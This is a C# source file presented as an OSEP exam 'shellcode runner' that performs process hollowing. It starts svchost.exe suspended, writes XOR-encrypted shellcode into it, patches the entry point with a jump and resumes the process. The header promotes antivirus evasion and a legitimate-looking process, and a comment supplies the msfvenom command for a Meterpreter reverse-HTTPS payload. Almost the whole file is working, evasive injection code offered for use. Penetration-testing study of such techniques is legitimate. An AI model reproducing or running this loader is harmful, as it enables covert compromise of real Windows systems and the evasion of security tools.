/*
╔══════════════════════════════════════════════════════════════════════════════╗
║         SHELLCODE RUNNER #4 - Process Hollowing (MOST STABLE)                ║
║                            OSEP Exam Ready                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Description: Creates suspended process, hollows it, injects shellcode       ║
║  Detection:   LOW-MEDIUM - Very stable shells                                ║
║  Use Case:    Primary injection method for OSEP exam                         ║
║  Target:      svchost.exe (default) - spawns as legitimate child process     ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  WHY USE THIS:                                                               ║
║  - Most stable Meterpreter sessions                                          ║
║  - Process appears legitimate in task manager                                ║
║  - Less likely to be killed by AV                                            ║
║  - Recommended by OSEP exam passers                                          ║
╚══════════════════════════════════════════════════════════════════════════════╝

COMPILATION:
  Visual Studio:  Build -> Release -> x64
  Command Line:   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:exe /platform:x64 /unsafe /out:hollow.exe hollow.cs

NOTE: Requires /unsafe flag for pointer operations
*/

using System;
using System.Runtime.InteropServices;

namespace ProcessHollowing
{
    class Program
    {
        // ============================================================
        // STRUCTURES
        // ============================================================
        
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct STARTUPINFO
        {
            public Int32 cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public Int32 dwFlags;
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr Reserved1;
            public IntPtr PebAddress;
            public IntPtr Reserved2;
            public IntPtr Reserved3;
            public IntPtr UniquePid;
            public IntPtr MoreReserved;
        }

        // ============================================================
        // P/INVOKE DECLARATIONS
        // ============================================================
        
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcess(
            string lpApplicationName,
            string lpCommandLine,
            IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes,
            bool bInheritHandles,
            uint dwCreationFlags,
            IntPtr lpEnvironment,
            string lpCurrentDirectory,
            [In] ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation
        );

        [DllImport("ntdll.dll", CallingConvention = CallingConvention.StdCall)]
        static extern int ZwQueryInformationProcess(
            IntPtr hProcess,
            int procInformationClass,
            ref PROCESS_BASIC_INFORMATION procInformation,
            uint ProcInfoLen,
            ref uint retlen
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            [Out] byte[] lpBuffer,
            int dwSize,
            out IntPtr lpNumberOfBytesRead
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            byte[] lpBuffer,
            int nSize,
            out IntPtr lpNumberOfBytesWritten
        );

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(
            IntPtr hProcess,
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect
        );

        [DllImport("kernel32.dll")]
        static extern uint ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        // ============================================================
        // CONSTANTS
        // ============================================================
        
        private const uint CREATE_SUSPENDED = 0x00000004;
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint PAGE_READWRITE = 0x04;
        private const int ProcessBasicInformation = 0;

        // ============================================================
        // XOR KEY
        // ============================================================
        
        private static byte xorKey = 0xfa;

        // ============================================================
        // ENCRYPTED SHELLCODE - REPLACE WITH YOUR PAYLOAD
        // ============================================================
        
        // msfvenom -p windows/x64/meterpreter/reverse_https LHOST=IP LPORT=443 -f raw -o payload.bin
        // XOR encrypt with key 0xfa
        static byte[] encryptedBuf = new byte[510] {
            // PLACEHOLDER - Replace with your XOR encrypted shellcode
            0x06,0xb2,0x79,0x1e,0x0a,0x12,0x3a,0xfa,0xfa,0xfa,0xbb,0xab,0xbb,0xaa,
            0xa8,0xab,0xac,0xb2,0xcb,0x28,0x9f,0xb2,0x71,0xa8,0x9a,0xb2,0x71,0xa8,
            0xe2,0xb2,0x71,0xa8,0xda,0xb2,0x71,0x88,0xaa,0xb2,0xf5,0x4d,0xb0,0xb0,
            0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xc6,0x9b,0x86,0xf8,0xd6,0xda,0xbb,
            0x3b,0x33,0xf7,0xbb,0xfb,0x3b,0x18,0x17,0xa8,0xbb,0xab,0xb2,0x71,0xa8,
            0xda,0x71,0xb8,0xc6,0xb2,0xfb,0x2a,0x71,0x7a,0x72,0xfa,0xfa,0xfa,0xb2,
            0x7f,0x3a,0x8e,0x9d,0xb2,0xfb,0x2a,0xaa,0x71,0xb2,0xe2,0xbe,0x71,0xba,
            0xda,0xb3,0xfb,0x2a,0x19,0xac,0xb2,0x05,0x33,0xbb,0x71,0xce,0x72,0xb2,
            0xfb,0x2c,0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xbb,0x3b,0x33,0xf7,0xbb,
            0xfb,0x3b,0xc2,0x1a,0x8f,0x0b,0xb6,0xf9,0xb6,0xde,0xf2,0xbf,0xc3,0x2b,
            0x8f,0x22,0xa2,0xbe,0x71,0xba,0xde,0xb3,0xfb,0x2a,0x9c,0xbb,0x71,0xf6,
            0xb2,0xbe,0x71,0xba,0xe6,0xb3,0xfb,0x2a,0xbb,0x71,0xfe,0x72,0xb2,0xfb,
            0x2a,0xbb,0xa2,0xbb,0xa2,0xa4,0xa3,0xa0,0xbb,0xa2,0xbb,0xa3,0xbb,0xa0,
            0xb2,0x79,0x16,0xda,0xbb,0xa8,0x05,0x1a,0xa2,0xbb,0xa3,0xa0,0xb2,0x71,
            0xe8,0x13,0xad,0x05,0x05,0xa7,0xb3,0x44,0x8d,0x89,0xc8,0xa5,0xc9,0xc8,
            0xfa,0xfa,0xbb,0xac,0xb3,0x73,0x1c,0xb2,0x7b,0x16,0x5a,0xfb,0xfa,0xfa,
            0xb3,0x73,0x1f,0xb3,0x46,0xf8,0xfa,0xfb,0x41,0x3a,0x52,0xd7,0x55,0xbb,
            0xae,0xb3,0x73,0x1e,0xb6,0x73,0x0b,0xb6,0xba,0xb6,0x8d,0xdc,0xfd,0x05,
            0x2f,0xb6,0x73,0x10,0x92,0xfb,0xfb,0xfa,0xfa,0xa3,0xbb,0x40,0xd3,0x91,
            0xfa,0x05,0x2f,0xaa,0xaa,0xb7,0xcb,0x33,0xb7,0xcb,0x3a,0xb2,0x05,0x3a,
            0xb2,0x73,0x28,0xb2,0x05,0x3a,0xb2,0x73,0x3b,0xbb,0x40,0x10,0xf5,0x25,
            0x1a,0x05,0x2f,0xb2,0x73,0x3d,0x90,0xea,0xbb,0xa2,0xb6,0x73,0x18,0xb2,
            0x73,0x03,0xbb,0x40,0x63,0x5f,0x8e,0x9b,0x05,0x2f,0xb2,0x7b,0x3e,0xba,
            0xf8,0xfa,0xfa,0xb3,0x42,0x99,0x97,0x9e,0xfa,0xfa,0xfa,0xfa,0xfa,0xbb,
            0xaa,0xbb,0xaa,0xb2,0x73,0x18,0xad,0xad,0xad,0xb7,0xcb,0x3a,0x90,0xf7,
            0xa3,0xbb,0xaa,0x18,0x06,0x9c,0x3d,0xbe,0xae,0xfb,0xfb,0xb2,0x77,0xbe,
            0xde,0xe2,0x3c,0xfa,0x92,0xb2,0x73,0x1c,0xac,0xaa,0xbb,0xaa,0xbb,0xaa,
            0xbb,0xaa,0xb3,0x05,0x3a,0xbb,0xaa,0xb3,0x05,0x32,0xb7,0x73,0x3b,0xb6,
            0x73,0x3b,0xbb,0x40,0x83,0x36,0xc5,0x7c,0x05,0x2f,0xb2,0xcb,0x28,0xb2,
            0x05,0x30,0x71,0xf4,0xbb,0x40,0xf2,0x7d,0xe7,0x9a,0x05,0x2f,0x41,0x0a,
            0x4f,0x58,0xac,0xbb,0x40,0x5c,0x6f,0x47,0x67,0x05,0x2f,0xb2,0x79,0x3e,
            0xd2,0xc6,0xfc,0x86,0xf0,0x7a,0x01,0x8f,0xff,0x41,0xbd,0xe9,0x88,0x95,
            0x90,0xfa,0xa3,0xbb,0x73,0x20,0x05,0x2f
        };

        // ============================================================
        // XOR DECRYPTION
        // ============================================================
        
        static byte[] DecryptShellcode(byte[] encrypted, byte key)
        {
            byte[] decrypted = new byte[encrypted.Length];
            for (int i = 0; i < encrypted.Length; i++)
            {
                decrypted[i] = (byte)(encrypted[i] ^ key);
            }
            return decrypted;
        }

        // ============================================================
        // MAIN EXECUTION
        // ============================================================
        
        static void Main(string[] args)
        {
            // Target process to hollow (use legitimate Windows binary)
            string targetPath = @"C:\Windows\System32\svchost.exe";
            
            // Allow custom target via argument
            if (args.Length > 0)
            {
                targetPath = args[0];
            }

            Console.WriteLine($"[*] Target: {targetPath}");

            // === DECRYPT SHELLCODE ===
            byte[] buf = DecryptShellcode(encryptedBuf, xorKey);
            Console.WriteLine($"[*] Decrypted shellcode: {buf.Length} bytes");

            // === CREATE SUSPENDED PROCESS ===
            STARTUPINFO si = new STARTUPINFO();
            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();

            bool result = CreateProcess(
                null,
                targetPath,
                IntPtr.Zero,
                IntPtr.Zero,
                false,
                CREATE_SUSPENDED,
                IntPtr.Zero,
                null,
                ref si,
                out pi
            );

            if (!result)
            {
                Console.WriteLine("[-] Failed to create suspended process");
                return;
            }
            Console.WriteLine($"[+] Created suspended process (PID: {pi.dwProcessId})");

            // === GET PEB ADDRESS ===
            PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
            uint returnLength = 0;

            int status = ZwQueryInformationProcess(
                pi.hProcess,
                ProcessBasicInformation,
                ref pbi,
                (uint)Marshal.SizeOf(pbi),
                ref returnLength
            );

            if (status != 0)
            {
                Console.WriteLine("[-] Failed to query process information");
                return;
            }
            Console.WriteLine($"[+] PEB Address: 0x{pbi.PebAddress.ToInt64():X}");

            // === READ IMAGE BASE ADDRESS FROM PEB ===
            // Image base is at PEB + 0x10 (64-bit)
            IntPtr imageBaseOffset = (IntPtr)(pbi.PebAddress.ToInt64() + 0x10);
            byte[] imageBaseBuffer = new byte[8];
            IntPtr bytesRead;

            ReadProcessMemory(
                pi.hProcess,
                imageBaseOffset,
                imageBaseBuffer,
                imageBaseBuffer.Length,
                out bytesRead
            );

            IntPtr imageBase = (IntPtr)BitConverter.ToInt64(imageBaseBuffer, 0);
            Console.WriteLine($"[+] Image Base: 0x{imageBase.ToInt64():X}");

            // === READ PE HEADERS ===
            byte[] peHeaderBuffer = new byte[0x200];
            ReadProcessMemory(
                pi.hProcess,
                imageBase,
                peHeaderBuffer,
                peHeaderBuffer.Length,
                out bytesRead
            );

            // Get entry point offset from PE header
            // e_lfanew is at offset 0x3C
            uint e_lfanew = BitConverter.ToUInt32(peHeaderBuffer, 0x3C);
            
            // Entry point RVA is at PE header + 0x28 (for 64-bit)
            uint entryPointRva = BitConverter.ToUInt32(peHeaderBuffer, (int)(e_lfanew + 0x28));
            IntPtr entryPoint = (IntPtr)(imageBase.ToInt64() + entryPointRva);
            Console.WriteLine($"[+] Entry Point: 0x{entryPoint.ToInt64():X}");

            // === ALLOCATE MEMORY FOR SHELLCODE ===
            IntPtr shellcodeAddr = VirtualAllocEx(
                pi.hProcess,
                IntPtr.Zero,
                (uint)buf.Length,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE
            );

            if (shellcodeAddr == IntPtr.Zero)
            {
                Console.WriteLine("[-] Failed to allocate memory");
                return;
            }
            Console.WriteLine($"[+] Shellcode allocated at: 0x{shellcodeAddr.ToInt64():X}");

            // === WRITE SHELLCODE ===
            IntPtr bytesWritten;
            WriteProcessMemory(
                pi.hProcess,
                shellcodeAddr,
                buf,
                buf.Length,
                out bytesWritten
            );
            Console.WriteLine($"[+] Wrote {bytesWritten.ToInt64()} bytes");

            // === WRITE JUMP TO SHELLCODE AT ENTRY POINT ===
            // We overwrite the entry point with a JMP to our shellcode
            // mov rax, <shellcode_addr>; jmp rax
            // 48 B8 <8 bytes addr> FF E0
            
            byte[] jumpCode = new byte[12];
            jumpCode[0] = 0x48;  // mov rax,
            jumpCode[1] = 0xB8;  // imm64
            
            byte[] addrBytes = BitConverter.GetBytes(shellcodeAddr.ToInt64());
            Array.Copy(addrBytes, 0, jumpCode, 2, 8);
            
            jumpCode[10] = 0xFF; // jmp rax
            jumpCode[11] = 0xE0;

            WriteProcessMemory(
                pi.hProcess,
                entryPoint,
                jumpCode,
                jumpCode.Length,
                out bytesWritten
            );
            Console.WriteLine("[+] Patched entry point with jump to shellcode");

            // === RESUME THREAD ===
            uint resumeResult = ResumeThread(pi.hThread);
            if (resumeResult == 0xFFFFFFFF)
            {
                Console.WriteLine("[-] Failed to resume thread");
                return;
            }
            Console.WriteLine("[+] Resumed thread - Process hollowing complete!");

            // === CLEANUP ===
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
        }
    }
}

/*
╔══════════════════════════════════════════════════════════════════════════════╗
║                    PROCESS HOLLOWING FLOW                                    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  1. CreateProcess (SUSPENDED)     Create target process in suspended state   ║
║              │                                                               ║
║              ▼                                                               ║
║  2. ZwQueryInformationProcess     Get PEB address                            ║
║              │                                                               ║
║              ▼                                                               ║
║  3. ReadProcessMemory             Read image base from PEB                   ║
║              │                                                               ║
║              ▼                                                               ║
║  4. ReadProcessMemory             Read PE headers, get entry point           ║
║              │                                                               ║
║              ▼                                                               ║
║  5. VirtualAllocEx                Allocate memory for shellcode              ║
║              │                                                               ║
║              ▼                                                               ║
║  6. WriteProcessMemory            Write shellcode to allocated memory        ║
║              │                                                               ║
║              ▼                                                               ║
║  7. WriteProcessMemory            Patch entry point with JMP to shellcode    ║
║              │                                                               ║
║              ▼                                                               ║
║  8. ResumeThread                  Resume process → executes shellcode        ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝

RECOMMENDED TARGET BINARIES:
  - C:\Windows\System32\svchost.exe (default, many instances running)
  - C:\Windows\System32\RuntimeBroker.exe (common on Win10/11)
  - C:\Windows\System32\dllhost.exe (COM surrogate)
*/
